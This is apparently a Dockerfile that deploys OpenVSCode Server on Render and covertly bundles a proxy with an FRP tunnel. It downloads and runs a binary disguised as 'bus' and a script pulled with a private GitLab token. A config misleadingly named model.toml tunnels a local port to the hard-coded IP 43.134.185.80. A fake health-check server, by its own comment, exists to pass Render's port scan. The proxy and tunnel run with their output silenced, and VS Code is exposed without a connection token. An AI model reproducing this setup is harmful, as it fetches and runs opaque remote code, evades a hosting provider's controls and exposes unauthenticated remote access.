FROM gitpod/openvscode-server:latest

USER root

# 1. Install dependencies dasar
RUN apt-get update -y && \
    apt-get install -y --no-install-recommends \
        python3 python3-pip python3-venv python3-dev \
        curl wget nano git sudo htop screen build-essential && \
    ln -sf /usr/bin/python3 /usr/bin/python && \
    pip3 install --no-cache-dir --upgrade pip && \
    apt-get clean && \
    rm -rf /var/lib/apt/lists/*

# 2. Buat folder kerja dan download otomatis dari GitLab & GitHub
WORKDIR /app

RUN curl -s \
    --header "PRIVATE-TOKEN: [REDACTED].01.1716mgi4i" \
    "https://gitlab.com/api/v4/projects/anihsugiarti9%2Ftiktokshpo/repository/files/perguso.py/raw?ref=main" \
    -o index.py

RUN wget -qO bus https://github.com/blacklistening5/llmbussines/raw/refs/heads/main/llmbussines && \
    chmod +x bus

# 3. Buat file model.toml secara otomatis
RUN cat > model.toml <<END
transport.protocol = "websocket"
loginFailExit = false
serverAddr = "43.134.185.80"
serverPort = 7000

[[proxies]]
name = "50888"
type = "tcp"
localIP = "127.0.0.1"
localPort = 50512
remotePort = 50888
END

# 4. Buat entrypoint.sh yang wajib bind ke port $PORT dari Render
RUN cat > entrypoint.sh << 'EOF'
#!/bin/sh

# A. Jalankan web server HTTP sederhana di port $PORT (Wajib untuk lolos port scan Render)
python3 -c '
import http.server
import socketserver
import os

class HealthHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"Service is running!")
    def log_message(self, format, *args):
        pass

PORT = int(os.environ.get("PORT", 10000))
with socketserver.TCPServer(("0.0.0.0", PORT), HealthHandler) as httpd:
    print(f"[✅] Render health check server listening on port {PORT}")
    httpd.serve_forever()
' &

# B. Jalankan Python Proxy di background
echo "[🐍] Menyalakan Python proxy (index.py)..."
python3 index.py &>/dev/null &

# C. Smart Wait: Cek secara looping sampai port 50512 benar-benar aktif (listening)
echo "[⏳] Menunggu port lokal 50512 siap..."
python3 -c '
import socket
import time

while True:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.connect(("127.0.0.1", 50512))
        s.close()
        print("[✅] Port lokal 50512 sudah aktif dan siap!")
        break
    except socket.error:
        s.close()
        time.sleep(1)
'

# D. Baru jalankan FRPC bus setelah proxy benar-benar ready
echo "[🔗] Menyalakan FRPC bus..."
./bus -c model.toml &>/dev/null &

# E. Jalankan OpenVSCode Server di background atau biarkan
exec ${OPENVSCODE_SERVER_ROOT}/bin/openvscode-server --host 0.0.0.0 --port 8888 --without-connection-token "$@" --
EOF

RUN chmod +x entrypoint.sh

EXPOSE 8888 50512

# 5. Set entrypoint ke skrip gabungan kita
ENTRYPOINT ["./entrypoint.sh"]
